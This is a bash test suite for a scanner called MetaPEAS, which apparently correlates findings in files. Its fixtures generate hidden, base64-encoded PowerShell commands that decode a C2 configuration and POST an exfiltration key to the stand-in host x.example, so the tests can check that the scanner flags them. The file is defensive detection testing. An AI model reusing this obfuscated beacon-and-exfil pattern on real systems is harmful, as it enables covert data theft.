#!/usr/bin/env bash
# MetaPEAS — Correlation layer tests (decode dedupe + chained findings).
set -e
source "$(dirname "$0")/../helpers.sh"

test_suite_start "Correlation Chain Tests"

TMP=$(mktemp -d)
trap 'rm -rf "$TMP"' EXIT

skip_if_no_tool python3 "correlation chain tests" || {
  test_suite_end
  exit 0
}

# ─── Fixture 1: encoded PS layer carrying C2 config → exfil chain ───────────
python3 - "$TMP/exfil_chain.txt" <<'PY'
import base64
import json
import sys

config = json.dumps(
    {"c2": "https://x.example/beacon", "exfil_key": "deadbeef"},
    separators=(",", ":"),
)
config_b64 = base64.b64encode(config.encode("ascii")).decode("ascii")
script = (
    "$config='%s'; $c=[Text.Encoding]::UTF8.GetString("
    "[Convert]::FromBase64String($config)) | ConvertFrom-Json; "
    "Invoke-WebRequest -Uri $c.c2 -Method Post -Body $c.exfil_key"
) % config_b64
token = base64.b64encode(script.encode("utf-16-le")).decode("ascii")
with open(sys.argv[1], "w", encoding="ascii") as handle:
    handle.write("powershell.exe -nop -w hidden -enc " + token + "\n")
PY

out=$(cd "$ROOT_DIR" && "$ROOT_DIR/metapeas" --no-color \
  --config "$ROOT_DIR/metapeas.conf" "$TMP/exfil_chain.txt" 2>&1)
assert_contains "$out" "Correlated exfil chain" \
  "encoded PS plus C2 emitted a correlated exfil chain finding"
assert_contains "$out" "https://x.example/beacon" \
  "exfil chain finding names the C2 URL"

# ─── Fixture 2: same -enc token repeated on three lines → dedupe PS hits ────
python3 - "$TMP/ps_dedupe.txt" <<'PY'
import base64
import sys

script = "$config='QUJD'; Invoke-WebRequest -Uri $c2 -Method Post"
token = base64.b64encode(script.encode("utf-16-le")).decode("ascii")
line = "powershell.exe -nop -w hidden -enc " + token + "\n"
with open(sys.argv[1], "w", encoding="ascii") as handle:
    handle.write(line * 3)
PY

out=$(cd "$ROOT_DIR" && "$ROOT_DIR/metapeas" --no-color \
  --config "$ROOT_DIR/metapeas.conf" "$TMP/ps_dedupe.txt" 2>&1)
ps_headlines=$(printf '%s\n' "$out" \
  | grep -c '^\[!!\] HIGH — Encoded PowerShell payload decoded' || true)
ps_verdict="ok"
(( ps_headlines <= 2 )) || ps_verdict="too_many:${ps_headlines}"
assert_contains "$ps_verdict" "ok" \
  "repeated encoded PowerShell payload collapses to at most 2 headline findings"

# ─── Fixture 3: brace token matched by flags group is not double-reported ──
printf 'RAIJIN{dedupe_token_ok}\n' > "$TMP/brace_dedupe.txt"
out=$(cd "$ROOT_DIR" && "$ROOT_DIR/metapeas" --no-color \
  --config "$ROOT_DIR/metapeas.conf" "$TMP/brace_dedupe.txt" 2>&1)
assert_contains "$out" "Juicy strings: CTF flag" \
  "recognized brace token still flags as a CTF flag"
assert_not_contains "$out" "Unrecognized brace-shaped flag token" \
  "recognized brace token is not also reported as a generic flag"

test_suite_end
